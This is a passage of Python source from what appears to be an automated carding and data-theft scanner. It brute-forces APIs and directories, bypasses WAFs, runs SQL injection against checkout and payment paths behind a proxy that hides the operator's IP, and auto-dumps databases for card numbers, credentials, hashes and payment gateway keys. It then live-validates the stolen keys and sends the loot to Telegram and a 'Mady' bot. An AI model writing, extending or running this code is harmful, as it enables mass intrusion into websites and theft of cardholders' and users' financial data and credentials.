                    # ─── Step 3c: API Endpoint Bruteforce ──────────────────────
                    # Probe common REST/GraphQL paths, OpenAPI specs, admin panels
                    # Skip when URL has params — API brute is discovery, not attack path
                    if getattr(self.config, "api_bruteforce_enabled", True) and not _has_query_params and not _recon_budget_exceeded():
                        try:
                            # Build custom paths from JS discoveries
                            custom_paths = []
                            if js_analysis_result and js_analysis_result.page_routes:
                                for route in js_analysis_result.page_routes:
                                    if route.startswith("/"):
                                        custom_paths.append(route)
                                        if not route.startswith("/api/"):
                                            custom_paths.append(f"/api{route}")

                            collected_cookies = result.get("cookies", {}).get("all", {})

                            api_brute_result = await asyncio.wait_for(
                                bruteforce_api(
                                    url=url,
                                    framework=detected_framework,
                                    cookies=collected_cookies
                                    if collected_cookies
                                    else None,
                                    custom_paths=custom_paths if custom_paths else None,
                                ),
                                timeout=self.config.stage_timeout_api_brute,
                            )

                            if api_brute_result.endpoints_found:
                                result["api_bruteforce"] = {
                                    "probed": api_brute_result.endpoints_probed,
                                    "open": len(api_brute_result.open_endpoints),
                                    "auth_required": len(
                                        api_brute_result.auth_endpoints
                                    ),
                                    "graphql_introspection": api_brute_result.graphql_introspection,
                                    "openapi_spec": api_brute_result.openapi_spec_url
                                    or None,
                                    "openapi_endpoints": len(
                                        api_brute_result.openapi_endpoints
                                    )
                                    if api_brute_result.openapi_endpoints
                                    else 0,
                                    "admin_panels": len(
                                        getattr(api_brute_result, "admin_panels", [])
                                        or []
                                    ),
                                }

                                # Feed discovered endpoints into SQLi testing pool
                                for ep in api_brute_result.open_endpoints:
                                    ep_parsed = urlparse(ep.url)
                                    discovered_param_urls.add(ep.url)
                                    if ep_parsed.query:
                                        discovered_param_urls.add(ep.url)

                                # Report to Telegram
                                bf_msg = (
                                    f"🔨 <b>API Bruteforce</b>\n"
                                    f"<code>{url[:60]}</code>\n"
                                    f"Probed: {api_brute_result.endpoints_probed}\n"
                                )
                                if api_brute_result.open_endpoints:
                                    bf_msg += f"✅ Open: <b>{len(api_brute_result.open_endpoints)}</b>\n"
                                    for ep in api_brute_result.open_endpoints[:3]:
                                        bf_msg += f"  {ep.method} <code>{ep.url[:60]}</code> [{ep.status}]\n"
                                if api_brute_result.auth_endpoints:
                                    bf_msg += f"🔒 Auth-required: <b>{len(api_brute_result.auth_endpoints)}</b>\n"
                                if api_brute_result.graphql_introspection:
                                    bf_msg += "📊 <b>GraphQL introspection OPEN!</b>\n"
                                if api_brute_result.openapi_spec_url:
                                    bf_msg += f"📋 OpenAPI: <code>{api_brute_result.openapi_spec_url[:60]}</code>\n"
                                    bf_msg += f"   Parsed: {len(api_brute_result.openapi_endpoints)} endpoints\n"
                                admin_panels = getattr(
                                    api_brute_result, "admin_panels", None
                                )
                                if admin_panels:
                                    bf_msg += (
                                        f"🔐 Admin Panels: <b>{len(admin_panels)}</b>\n"
                                    )
                                    for ap in admin_panels[:3]:
                                        bf_msg += f"  <code>{ap.url[:60]}</code>\n"

                                await self._report_dedup(url, "api_brute", url[:60], bf_msg)
                                logger.info(
                                    f"[API] {url[:50]} → {len(api_brute_result.open_endpoints)} open, "
                                    f"{len(api_brute_result.auth_endpoints)} auth, "
                                    f"graphql={'YES' if api_brute_result.graphql_introspection else 'no'}"
                                )
                        except asyncio.TimeoutError:
                            logger.debug(f"[API] Bruteforce timed out for {url[:60]}")
                        except Exception as e:
                            logger.warning(
                                f"[API] Bruteforce failed for {url[:60]}: {e}"
                            )

                    # ─── Step 3d: Directory Fuzzing ────────────────────────────
                    # Probe for sensitive files, backups, configs, exposed repos
                    # Skip when URL has params — dir fuzz is discovery, not attack path
                    if getattr(self.config, "dir_fuzz_enabled", True) and not _has_query_params and not _recon_budget_exceeded():
                        try:
                            dir_result = await asyncio.wait_for(
                                fuzz_directories(
                                    url, session=session, timeout=5.0,
                                    wordlist_path=getattr(self.config, "dir_fuzz_wordlist_path", ""),
                                    recursive=getattr(self.config, "dir_fuzz_recursive", True),
                                ),
                                timeout=self.config.stage_timeout_dir_fuzz,
                            )
                            if dir_result.hits:
                                result["dir_fuzz"] = {
                                    "probed": dir_result.total_probed,
                                    "found": dir_result.total_found,
                                    "sensitive": len(dir_result.sensitive_files),
                                    "backups": len(dir_result.backup_files),
                                    "configs": len(dir_result.config_files),
                                    "api_specs": len(getattr(dir_result, 'api_specs', [])),
                                    "technology": getattr(dir_result, 'technology', ''),
                                }

                                # Feed discovered paths with query params into SQLi pool
                                for hit in dir_result.hits:
                                    parsed_hit = urlparse(hit.url)
                                    if parsed_hit.query:
                                        discovered_param_urls.add(hit.url)

                                # Report sensitive findings
                                if (
                                    dir_result.sensitive_files
                                    or dir_result.backup_files
                                ):
                                    df_msg = (
                                        f"📂 <b>Directory Fuzzing</b>\n"
                                        f"<code>{url[:60]}</code>\n"
                                        f"Probed: {dir_result.total_probed} | Found: {dir_result.total_found}\n"
                                    )
                                    if dir_result.sensitive_files:
                                        df_msg += f"⚠️ <b>Sensitive: {len(dir_result.sensitive_files)}</b>\n"
                                        for sf in dir_result.sensitive_files[:5]:
                                            df_msg += f"  [{sf.status}] <code>{sf.url[-60:]}</code>\n"
                                            if sf.reason:
                                                df_msg += f"    → {sf.reason}\n"
                                    if dir_result.backup_files:
                                        df_msg += f"💾 <b>Backups: {len(dir_result.backup_files)}</b>\n"
                                        for bf in dir_result.backup_files[:5]:
                                            df_msg += f"  [{bf.status}] <code>{bf.url[-60:]}</code>\n"
                                    if dir_result.config_files:
                                        df_msg += f"⚙️ <b>Configs: {len(dir_result.config_files)}</b>\n"
                                        for cf in dir_result.config_files[:5]:
                                            df_msg += f"  [{cf.status}] <code>{cf.url[-60:]}</code>\n"

                                    await self._report_dedup(url, "dir_fuzz", url[:60], df_msg)
                                    # v7.4: Use new dedicated reporter
                                    if self.reporter:
                                        try:
                                            _secrets = sum(
                                                len(getattr(h, 'secrets_found', []))
                                                for h in dir_result.hits
                                            )
                                            await self.reporter.report_dir_fuzz(
                                                url, dir_result.total_found,
                                                sensitive=len(dir_result.sensitive_files),
                                                api_specs=len(getattr(dir_result, 'api_specs', [])),
                                                secrets_found=_secrets,
                                                technology=getattr(dir_result, 'technology', ''),
                                            )
                                        except Exception:
                                            pass
                                    logger.info(
                                        f"[DirFuzz] {url[:50]} → {dir_result.total_found} hits "
                                        f"({len(dir_result.sensitive_files)} sensitive)"
                                    )
                        except asyncio.TimeoutError:
                            logger.debug(f"[DirFuzz] Timed out for {url[:60]}")
                        except Exception as e:
                            logger.debug(f"[DirFuzz] Failed for {url[:60]}: {e}")

                    # Step 3d: Google Cache bypass (v3.2) — try fetching from cache to bypass WAFs
                    if waf_name and self.dork_mutator and HAS_DORK_MUTATOR:
                        try:
                            cache_urls = self.dork_mutator.get_cache_urls(url)
                            for cache_url in cache_urls[:2]:
                                try:
                                    async with session.get(
                                        cache_url, ssl=False,
                                        timeout=aiohttp.ClientTimeout(total=8),
                                    ) as resp:
                                        if resp.status == 200:
                                            cache_html = await resp.text()
                                            # Extract real URLs from cached page
                                            extracted = self.dork_mutator.extract_urls_from_cache(
                                                cache_html, domain
                                            )
                                            for ex_url in extracted:
                                                discovered_param_urls.add(ex_url)
                                            if extracted:
                                                logger.info(f"[Cache] Found {len(extracted)} URLs "
                                                           f"from cache for {domain}")
                                            break
                                except Exception as _exc:
                                    logger.debug(f"Suppressed Exception: {_exc}")
                                    continue
                        except Exception as e:
                            logger.debug(f"[Cache] Cache bypass failed: {e}")

                    # Step 4: SQLi Testing (now with cookie/header/POST injection + WAF bypass)
                    # Also test param URLs discovered by the recursive crawler
                    # v10g: Paramless payment/port URLs get probe param injected (was silently skipped)
                    _sqli_test_url = url
                    if self.config.sqli_enabled and not _has_query_params:
                        _payment_path_kw = (
                            "checkout", "cart", "payment", "pay", "order",
                            "product", "purchase", "billing", "shop", "buy",
                        )
                        _up_lower = _url_parsed.path.lower()
                        if (
                            any(kw in _up_lower for kw in _payment_path_kw)
                            or result.get("source") in (
                                "payment_checkout", "port_scan", "payment_discovery"
                            )
                            or bool(result.get("alt_http_ports"))
                        ):
                            _sqli_test_url = url + ("&" if "?" in url else "?") + "id=1"
                    if self.config.sqli_enabled and (_has_query_params or _sqli_test_url != url):
                        try:
                            # Set proxy for SQLi requests (avoids exposing server IP)
                            self.sqli_scanner.proxy = _url_proxy
                            sqli_results = await asyncio.wait_for(
                                self.sqli_scanner.scan(
                                    _sqli_test_url,
                                    session,
                                    waf_name=waf_name,
                                    protection_info=waf_info,
                                ),
                                timeout=self.config.stage_timeout_sqli,
                            )

                            # Alt-HTTP WAF bypass: if no SQLi on port 443 but alt-HTTP ports open
                            if not sqli_results and result.get("alt_http_ports"):
                                from urllib.parse import urlparse as _up, urlunparse
                                for alt_port in result["alt_http_ports"][:2]:
                                    _pu = _up(url)
                                    alt_url = urlunparse((
                                        "http", f"{_pu.hostname}:{alt_port}",
                                        _pu.path, _pu.params, _pu.query, _pu.fragment,
                                    ))
                                    logger.info(f"[WAF-Bypass] Retrying SQLi on alt port {alt_port}: {alt_url}")
                                    try:
                                        sqli_results = await self.sqli_scanner.scan(
                                            alt_url, session, waf_name=None,
                                        )
                                        if sqli_results:
                                            logger.info(f"[WAF-Bypass] SQLi found on port {alt_port}!")
                                            break
                                    except Exception as _exc:
                                        logger.debug(f"Suppressed Exception: {_exc}")
                                        continue

                            if sqli_results:
                                result["sqli"] = [
                                    {
                                        "param": r.parameter,
                                        "type": r.injection_type,
                                        "dbms": r.dbms,
                                        "technique": r.technique,
                                        "columns": r.column_count,
                                        "db_version": r.db_version,
                                        "current_db": r.current_db,
                                        "injection_point": r.injection_point,
                                    }
                                    for r in sqli_results
                                ]

                                for sqli in sqli_results:
                                    vuln_record = {
                                        "url": url,
                                        "param": sqli.parameter,
                                        "type": sqli.injection_type,
                                        "dbms": sqli.dbms,
                                        "technique": sqli.technique,
                                        "injection_point": sqli.injection_point,
                                        "confidence": sqli.confidence,
                                        "db_version": sqli.db_version,
                                        "current_db": sqli.current_db,
                                        "current_user": sqli.current_user,
                                        "column_count": sqli.column_count,
                                        "payload_used": sqli.payload_used,
                                        "prefix": getattr(sqli, "prefix", "'"),
                                        "suffix": getattr(sqli, "suffix", "-- -"),
                                        "time": datetime.now().isoformat(),
                                    }
                                    self.vulnerable_urls.append(vuln_record)
                                    self.db.add_vulnerable_url(vuln_record)

                                    # Report vulnerability (with port access buttons)
                                    await self.reporter.report_sqli_vuln(
                                        url,
                                        sqli.parameter,
                                        sqli.dbms,
                                        sqli.injection_type,
                                        {
                                            "db_version": sqli.db_version,
                                            "current_db": sqli.current_db,
                                            "column_count": sqli.column_count,
                                            "injection_point": sqli.injection_point,
                                        },
                                        port_data=result.get("ports"),
                                    )

                                    # Step 5: Unified Auto-Dump (v3.18 — replaces old steps 5/5b)
                                    # Uses AutoDumper to chain: best-dumper-selection → dump → deep-parse
                                    # → key validation → hash ID → combo gen → file gen → TG upload → deeper tables
                                    if self.config.dumper_enabled and self.auto_dumper:
                                        _dump_timeout = getattr(self.config, 'stage_timeout_dump', 120)
                                        try:
                                            parsed = await asyncio.wait_for(
                                                self.auto_dumper.auto_dump(
                                                    sqli, session, waf_name=waf_name
                                                ),
                                                timeout=_dump_timeout,
                                            )
                                            if parsed and parsed.total_rows > 0:
                                                result["dumps"].append(
                                                    {
                                                        "source": parsed.source,
                                                        "tables": len(
                                                            parsed.tables_dumped
                                                        ),
                                                        "rows": parsed.total_rows,
                                                        "cards": len(parsed.cards),
                                                        "creds": len(
                                                            parsed.credentials
                                                        ),
                                                        "keys": len(
                                                            parsed.gateway_keys
                                                        ),
                                                        "secrets": len(parsed.secrets),
                                                        "valid_keys": len(
                                                            parsed.valid_keys
                                                        ),
                                                        "hashes": len(parsed.hashes),
                                                        "emails": len(parsed.emails),
                                                        "combos": len(
                                                            parsed.combos_user_pass
                                                        )
                                                        + len(parsed.combos_email_pass),
                                                        "files": list(
                                                            parsed.files.keys()
                                                        ),
                                                        # v7.0 F.1: pass creds for exploit chaining
                                                        "_cred_list": parsed.credentials[:20],
                                                    }
                                                )
                                                # Feed dump report to Mady
                                                if self.mady_feeder:
                                                    try:
                                                        self.mady_feeder.feed_dump(
                                                            url,
                                                            sqli.dbms or "Unknown",
                                                            sqli.current_db or "N/A",
                                                            tables=len(
                                                                parsed.tables_dumped
                                                            ),
                                                            rows=parsed.total_rows,
                                                            cards=len(parsed.cards),
                                                            credentials=len(
                                                                parsed.credentials
                                                            ),
                                                            gateway_keys=len(
                                                                parsed.gateway_keys
                                                            ),
                                                            dump_type=sqli.injection_type,
                                                            source="auto_dump",
                                                            extra={
                                                                "hashes": len(
                                                                    parsed.hashes
                                                                ),
                                                                "emails": len(
                                                                    parsed.emails
                                                                ),
                                                                "combos": len(
                                                                    parsed.combos_user_pass
                                                                )
                                                                + len(
                                                                    parsed.combos_email_pass
                                                                ),
                                                                "files": list(
                                                                    parsed.files.keys()
                                                                ),
                                                            },
                                                        )
                                                    except Exception as e:
                                                        logger.debug(f"storing dump results in DB: {e}")
                                                # Sync high-value finds to in-memory state
                                                if parsed.cards:
                                                    self.found_cards.extend(
                                                        parsed.cards
                                                    )
                                                # v9.1: Validate dump-discovered gateway keys before posting
                                                _dump_keys_to_validate = []
                                                for key_entry in parsed.gateway_keys:
                                                    _dump_keys_to_validate.append(
                                                        {"raw": key_entry, "source": f"auto_dump_{parsed.source}"}
                                                    )
                                                for vk in parsed.valid_keys:
                                                    _dump_keys_to_validate.append(
                                                        {"raw": vk, "source": "auto_dump_validated"}
                                                    )

                                                for _dk in _dump_keys_to_validate:
                                                    _ke = _dk["raw"]
                                                    _src = _dk["source"]
                                                    _kt = _ke.get("type", "db_key")
                                                    _kv = _ke.get("value", "")

                                                    # ── Live-validate via API before posting ──
                                                    _dump_is_live = None
                                                    if self.key_validator and _kv:
                                                        _detected = self.key_validator.detect_keys(_kv)
                                                        if _detected:
                                                            try:
                                                                _kv_result = await self.key_validator.validate_and_report(
                                                                    _detected[0]["type"],
                                                                    _detected[0]["value"],
                                                                    source_url=url,
                                                                )
                                                                _dump_is_live = _kv_result.is_live
                                                                if not _kv_result.is_live:
                                                                    logger.info(
                                                                        f"🔴 Dead dump key filtered: {_kt} from {url[:50]}"
                                                                    )
                                                            except Exception as e:
                                                                logger.debug(f"Dump key validation failed: {e}")

                                                    # Only store in memory + DB if live or unvalidated — purge dead dump keys
                                                    if _dump_is_live is not False:
                                                        self.found_gateways.append(
                                                            {
                                                                "url": url,
                                                                "type": _kt,
                                                                "value": _kv,
                                                                "source": _src,
                                                                "time": datetime.now().isoformat(),
                                                                "is_live": _dump_is_live,
                                                            }
                                                        )
                                                    else:
                                                        logger.info(
                                                            f"🗑️ Purged dead dump key from DB: {_kt} from {url[:50]}"
                                                        )

                                                    # Only feed to Mady if validated live
                                                    # (validate_and_report already sent Telegram for live keys)
                                                    if self.mady_feeder and _dump_is_live is True:
                                                        try:
                                                            fed = self.mady_feeder.feed_gateway(
                                                                url, _kt, _kv,
                                                                extra={"is_live": True},
                                                                source=_src,
                                                            )
                                                            if fed:
                                                                result["mady_fed"] = (
                                                                    result.get("mady_fed", 0) + 1
                                                                )
                                                        except Exception as e:
                                                            logger.debug(f"mady_fed counter increment: {e}")
                                                    elif _dump_is_live is False:
                                                        pass  # Dead → skip Telegram entirely
                                                    elif _dump_is_live is None and _kv:
                                                        # No validator — post as-is if key looks real
                                                        if (
                                                            _kt not in _SKIP_GATEWAY_TYPES
                                                            and len(_kv.strip()) >= 8
                                                            and self.reporter
                                                        ):
                                                            try:
                                                                await self.reporter.report_secret(
                                                                    url, _kt, _kt, _kv,
                                                                    confidence=0.75,
                                                                    category="gateway",
                                                                )
                                                            except Exception as _re:
                                                                logger.debug(f"Dump key report error: {_re}")
                                                        else:
                                                            logger.info(
                                                                f"⏭️ Unvalidated dump key held back: {_kt} from {url[:50]}"
                                                            )

                                                # Step 5b: Full Database Dump (v4.1)
                                                # After targeted dump succeeds, extract ENTIRE DB
                                                if getattr(self.config, 'dumper_full_db', False):
                                                    try:
                                                        full_db_path = await self.auto_dumper.full_db_dump(
                                                            sqli, session,
                                                            parsed_from_targeted=parsed,
                                                        )
                                                        if full_db_path:
                                                            logger.info(
                                                                f"Full DB dump saved: {full_db_path}"
                                                            )
                                                            result["full_db_dump"] = full_db_path
                                                    except Exception as e:
                                                        logger.debug(
                                                            f"Full DB dump error: {e}"
                                                        )

                                        except asyncio.TimeoutError:
                                            logger.warning(
                                                f"[AutoDump] Timed out after {_dump_timeout}s for {url[:60]}"
                                            )
                                        except Exception as e:
                                            logger.warning(
                                                f"Auto-dump error for {url}: {e}"
                                            )
                                            # Fallback to legacy dumper on auto_dump failure
                                            if sqli.injection_type == "union":
                                                dump = await self.dumper.targeted_dump(
                                                    sqli, session
                                                )
                                                if (
                                                    dump.has_valuable_data
                                                    or dump.total_rows > 0
                                                ):
                                                    saved = self.dumper.save_dump(dump)
                                                    result["dumps"].append(
                                                        {
                                                            "tables": len(dump.tables),
                                                            "rows": dump.total_rows,
                                                            "cards": len(
                                                                dump.card_data
                                                            ),
                                                            "files": saved,
                                                        }
                                                    )
                                                    await self.reporter.report_data_dump(
                                                        url,
                                                        dump.dbms,
                                                        dump.database,
                                                        dump.tables,
                                                        {
                                                            t: len(rows)
                                                            for t, rows in dump.data.items()
                                                        },
                                                        saved,
                                                    )
                                                    # Feed dump to Mady
                                                    if self.mady_feeder:
                                                        try:
                                                            self.mady_feeder.feed_dump(
                                                                url,
                                                                dump.dbms,
                                                                dump.database or "N/A",
                                                                tables=len(dump.tables),
                                                                rows=dump.total_rows,
                                                                cards=len(
                                                                    dump.card_data
                                                                ),
                                                                dump_type="union",
                                                                source="legacy_union",
                                                            )
                                                        except Exception as e:
                                                            logger.debug(f"storing union dump results: {e}")

                                    # Legacy fallback: if auto_dumper disabled, use old path
                                    elif (
                                        self.config.dumper_enabled
                                        and not self.auto_dumper
                                    ):
                                        if sqli.injection_type == "union":
                                            dump = await self.dumper.targeted_dump(
                                                sqli, session
                                            )
                                            if (
                                                dump.has_valuable_data
                                                or dump.total_rows > 0
                                            ):
                                                saved = self.dumper.save_dump(dump)
                                                result["dumps"].append(
                                                    {
                                                        "tables": len(dump.tables),
                                                        "rows": dump.total_rows,
                                                        "cards": len(dump.card_data),
                                                        "files": saved,
                                                    }
                                                )
                                                await self.reporter.report_data_dump(
                                                    url,
                                                    dump.dbms,
                                                    dump.database,
                                                    dump.tables,
                                                    {
                                                        t: len(rows)
                                                        for t, rows in dump.data.items()
                                                    },
                                                    saved,
                                                )
                                                # Feed dump to Mady
                                                if self.mady_feeder:
                                                    try:
                                                        self.mady_feeder.feed_dump(
                                                            url,
                                                            dump.dbms,
                                                            dump.database or "N/A",
                                                            tables=len(dump.tables),
                                                            rows=dump.total_rows,
                                                            cards=len(dump.card_data),
                                                            dump_type="union",
                                                            source="legacy_union",
                                                        )
                                                    except Exception as e:
                                                        logger.debug(f"storing union dump results: {e}")
                                        elif (
                                            self.config.dumper_blind_enabled
                                            and sqli.injection_type
                                            in ("boolean", "time")
                                        ):
                                            dump = (
                                                await self.dumper.blind_targeted_dump(
                                                    sqli, session
                                                )
                                            )
                                            if (
                                                dump.has_valuable_data
                                                or dump.total_rows > 0
                                            ):
                                                saved = self.dumper.save_dump(
                                                    dump, prefix="blind_"
                                                )
                                                result["dumps"].append(
                                                    {
                                                        "type": f"blind_{sqli.injection_type}",
                                                        "tables": len(dump.tables),
                                                        "rows": dump.total_rows,
                                                        "files": saved,
                                                    }
                                                )
                                                # Feed blind dump to Mady
                                                if self.mady_feeder:
                                                    try:
                                                        self.mady_feeder.feed_dump(
                                                            url,
                                                            dump.dbms,
                                                            dump.database or "N/A",
                                                            tables=len(dump.tables),
                                                            rows=dump.total_rows,
                                                            dump_type=sqli.injection_type,
                                                            source="legacy_blind",
                                                        )
                                                    except Exception as e:
                                                        logger.debug(f"storing blind dump results: {e}")
                        except Exception as e:
                            self._track_error("sqli", f"SQLi scan failed: {type(e).__name__}: {str(e)[:120]}", url)

                    # Step 6: SQLi on crawler-discovered param URLs (v3.9)
                    if (
                        self.config.sqli_enabled
                        and discovered_param_urls
                        and self.crawler
                        and crawl_result
                    ):
                        crawl_sqli_limit = getattr(
                            self.config, "deep_crawl_sqli_limit", 20  # v3.6.6: match config default
                        )
                        # Filter out the original URL (already tested above)
                        extra_targets = [u for u in discovered_param_urls if u != url]
                        # Decode HTML entities in crawl-discovered URLs
                        extra_targets = [html_module.unescape(u) for u in extra_targets]

                        # Skip URLs whose param values contain full URLs (causes SSRF-like hangs)
                        def _safe_param_url(u):
                            try:
                                from urllib.parse import parse_qs, urlparse as _up

                                qs = parse_qs(_up(u).query)
                                for vals in qs.values():
                                    for v in vals:
                                        if v.startswith(("http://", "https://")):
                                            return False
                            except Exception as e:
                                logger.debug(f"URL validation check: {e}")
                            return True

                        extra_targets = [u for u in extra_targets if _safe_param_url(u)]

                        # Skip static resources — they never yield SQLi and always timeout
                        _static_sqli_exts = ('.js', '.css', '.png', '.jpg', '.jpeg', '.gif', '.svg',
                                             '.ico', '.woff', '.woff2', '.ttf', '.map', '.webp', '.pdf')
                        extra_targets = [
                            u for u in extra_targets
                            if not urlparse(u).path.lower().rsplit('?', 1)[0].endswith(_static_sqli_exts)
                        ]

                        # v7.2 P1: Dedup crawl URLs against endpoint fingerprint set
                        deduped_targets = []
                        for u in extra_targets:
                            fp = _endpoint_fingerprint(u)
                            if fp not in self._endpoint_fps:
                                self._endpoint_fps.add(fp)
                                deduped_targets.append(u)
                        extra_targets = deduped_targets

                        if extra_targets:
                            extra_targets = extra_targets[:crawl_sqli_limit]

                            # ── Parallel crawl-discovered SQLi testing ──
                            async def _test_crawl_sqli(extra_url):
                                """Test a single crawl-discovered URL for SQLi and auto-dump."""
                                try:
                                    extra_sqli = await asyncio.wait_for(
                                        self.sqli_scanner.scan(
                                            extra_url,
                                            session,
                                            waf_name=waf_name,
                                            protection_info=waf_info,
                                        ),
                                        timeout=25,  # v3.6.6: Increased from 15s
                                    )
                                    return (extra_url, extra_sqli)
                                except asyncio.TimeoutError:
                                    return (extra_url, None)
                                except Exception:
                                    return (extra_url, None)

                            # Fire all crawl SQLi tests in parallel (bounded by scanner semaphore)
                            crawl_tasks = [_test_crawl_sqli(u) for u in extra_targets]
                            crawl_results = await asyncio.gather(*crawl_tasks, return_exceptions=True)

                            for cr in crawl_results:
                                if isinstance(cr, Exception) or cr is None:
                                    continue
                                extra_url, extra_sqli = cr
                                if not extra_sqli:
                                    continue
                                for sqli in extra_sqli:
                                            vuln_record = {
                                                "url": extra_url,
                                                "param": sqli.parameter,
                                                "type": sqli.injection_type,
                                                "dbms": sqli.dbms,
                                                "technique": sqli.technique,
                                                "injection_point": sqli.injection_point,
                                                "confidence": sqli.confidence,
                                                "db_version": sqli.db_version,
                                                "current_db": sqli.current_db,
                                                "current_user": sqli.current_user,
                                                "column_count": sqli.column_count,
                                                "payload_used": sqli.payload_used,
                                                "time": datetime.now().isoformat(),
                                                "source": "recursive_crawl",
                                            }
                                            self.vulnerable_urls.append(vuln_record)
                                            self.db.add_vulnerable_url(vuln_record)
                                            result["sqli"].append(
                                                {
                                                    "param": sqli.parameter,
                                                    "type": sqli.injection_type,
                                                    "dbms": sqli.dbms,
                                                    "technique": sqli.technique,
                                                    "columns": sqli.column_count,
                                                    "db_version": sqli.db_version,
                                                    "current_db": sqli.current_db,
                                                    "injection_point": sqli.injection_point,
                                                    "source_url": extra_url,
                                                }
                                            )
                                            await self.reporter.report_sqli_vuln(
                                                extra_url,
                                                sqli.parameter,
                                                sqli.dbms,
                                                sqli.injection_type,
                                                {
                                                    "db_version": sqli.db_version,
                                                    "current_db": sqli.current_db,
                                                    "column_count": sqli.column_count,
                                                    "injection_point": sqli.injection_point,
                                                    "source": "Discovered via recursive crawl",
                                                },
                                                port_data=result.get("ports"),
                                            )

                                            # Auto-dump crawl-discovered SQLi too
                                            if self.config.dumper_enabled and self.auto_dumper:
                                                try:
                                                    parsed = await self.auto_dumper.auto_dump(
                                                        sqli, session, waf_name=waf_name
                                                    )
                                                    if parsed and parsed.total_rows > 0:
                                                        result["dumps"].append(
                                                            {
                                                                "source": f"crawl_{parsed.source}",
                                                                "tables": len(parsed.tables_dumped),
                                                                "rows": parsed.total_rows,
                                                                "cards": len(parsed.cards),
                                                                "creds": len(parsed.credentials),
                                                                "keys": len(parsed.gateway_keys),
                                                                "secrets": len(parsed.secrets),
                                                                "valid_keys": len(parsed.valid_keys),
                                                                "hashes": len(parsed.hashes),
                                                                "emails": len(parsed.emails),
                                                                "combos": len(parsed.combos_user_pass) + len(parsed.combos_email_pass),
                                                                "files": list(parsed.files.keys()),
                                                            }
                                                        )
                                                        logger.info(f"Crawl-discovered dump: {extra_url[:50]} → {parsed.total_rows} rows, {len(parsed.cards)} cards")

                                                        # Full DB dump for crawl-discovered SQLi too
                                                        if getattr(self.config, 'dumper_full_db', False):
                                                            try:
                                                                await self.auto_dumper.full_db_dump(
                                                                    sqli, session,
                                                                    parsed_from_targeted=parsed,
                                                                )
                                                            except Exception as fde:
                                                                logger.debug(f"Crawl full DB dump: {fde}")

                                                except Exception as e:
                                                    logger.debug(f"Crawl-discovered dump failed: {e}")

                    # Step 7: ML False Positive Filter on SQLi results (v3.14)
                    if self.ml_filter and result.get("sqli"):
                        filtered_sqli = []
                        for sqli_entry in result["sqli"]:
                            # Build a lightweight object the ML filter can read attrs from
                            class _SQLiProxy:
                                pass

                            proxy = _SQLiProxy()
                            proxy.url = sqli_entry.get("source_url", url)
                            proxy.parameter = sqli_entry.get("param", "")
                            proxy.injection_type = sqli_entry.get("type", "")
                            proxy.dbms = sqli_entry.get("dbms", "")
                            proxy.confidence = sqli_entry.get("confidence", 0.5)
                            proxy.column_count = sqli_entry.get("columns", 0)
                            proxy.payload_used = sqli_entry.get("payload_used", "")
                            proxy.technique = sqli_entry.get("technique", "")
                            proxy.db_version = sqli_entry.get("db_version", "")
                            try:
                                fr = self.ml_filter.filter_sqli(sqli_result=proxy)
                                # v9.6: LLM second opinion for ambiguous scores
                                try:
                                    fr = await self.ml_filter.llm_second_opinion(fr)
                                except Exception:
                                    pass
                                if fr.is_positive:
                                    sqli_entry["ml_confidence"] = fr.confidence
                                    filtered_sqli.append(sqli_entry)
                                else:
                                    logger.info(
                                        f"🧠 ML filter rejected SQLi on {url} param={sqli_entry.get('param')} "
                                        f"(score={fr.score:.2f}, threshold={self.config.ml_filter_threshold})"
                                    )
                            except Exception as e:
                                logger.debug(f"ML filter error: {e}")
                                filtered_sqli.append(sqli_entry)  # Keep on error
                        result["sqli"] = filtered_sqli

                    # Step 8: OOB SQLi Testing (v3.11)
                    if self.oob_injector and self.config.sqli_enabled:
                        try:
                            oob_result = await self.oob_injector.test_and_report(
                                url, session
                            )
                            if oob_result and oob_result.vulnerable:
                                result["oob"].append(
                                    {
                                        "parameter": oob_result.parameter,
                                        "dbms": oob_result.dbms,
                                        "channel": oob_result.channel,
                                        "extraction": oob_result.extraction,
                                        "callbacks": oob_result.callbacks_received,
                                        "severity": oob_result.severity,
                                        "creds_dumped": oob_result.creds_dumped[:10] if oob_result.creds_dumped else [],
                                        "files_read": oob_result.files_read[:5] if oob_result.files_read else [],
                                    }
                                )
                                # v7.7: Wire dedicated reporter method
                                if self.reporter:
                                    try:
                                        await self.reporter.report_oob(
                                            url=url, dbms=oob_result.dbms,
                                            channel=oob_result.channel,
                                            creds_dumped=bool(oob_result.creds_dumped),
                                            files_read=bool(oob_result.files_read),
                                            severity=oob_result.severity,
                                            confidence=0.90,
                                            details=oob_result.extraction[:200] if oob_result.extraction else "",
                                        )
                                    except Exception:
                                        pass
                        except Exception as e:
                            logger.debug(f"OOB SQLi test failed: {e}")

                    # Step 9: Enhanced Union Dumping for non-MySQL DBMS (v3.12)
                    if self.union_dumper and result.get("sqli"):
                        for sqli_entry in result["sqli"]:
                            dbms = sqli_entry.get("dbms", "").lower()
                            # Use multi-DBMS dumper for confirmed union SQLi
                            if sqli_entry.get("type") == "union" and dbms in (
                                "mssql",
                                "postgresql",
                                "oracle",
                                "sqlite",
                            ):
                                try:
                                    union_result = await self.union_dumper.dump(
                                        url=sqli_entry.get("source_url", url),
                                        parameter=sqli_entry.get("param", ""),
                                        session=session,
                                        dbms_hint=dbms,
                                        prefix=sqli_entry.get("prefix", "'"),
                                    )
                                    if union_result and union_result.rows_extracted > 0:
                                        result["dumps"].append(
                                            {
                                                "type": f"union_{dbms}",
                                                "dbms": union_result.dbms,
                                                "tables": union_result.total_tables,
                                                "rows": union_result.rows_extracted,
                                                "version": union_result.version,
                                                "user": union_result.current_user,
                                                "database": union_result.current_db,
                                            }
                                        )
                                        await self.reporter.report_data_dump(
                                            sqli_entry.get("source_url", url),
                                            union_result.dbms,
                                            union_result.current_db,
                                            union_result.tables,
                                            {
                                                t: union_result.rows_extracted
                                                for t in union_result.tables
                                            },
                                            {},
                                        )
                                except Exception as e:
                                    logger.debug(f"Multi-DBMS union dump failed: {e}")

                    # Step 10: API Key Validation on discovered secrets (v3.13)
                    if self.key_validator and result.get("secrets"):
                        try:
                            keys_to_validate = []
                            for s in result["secrets"]:
                                detected = self.key_validator.detect_keys(
                                    s.get("value", "")
                                )
                                keys_to_validate.extend(detected)

                            if keys_to_validate:
                                batch = await self.key_validator.validate_batch(
                                    keys_to_validate,
                                    url,
                                )
                                if batch:
                                    result["key_validations"] = [
                                        {
                                            "key_type": v.key_type,
                                            "is_live": v.is_live,
                                            "confidence": v.confidence,
                                            "risk_level": v.risk_level,
                                            "display_key": v.key_value,
                                        }
                                        for v in batch.results
                                    ]
                                    # Feed ALL validated live keys to Mady bot
                                    if self.mady_feeder:
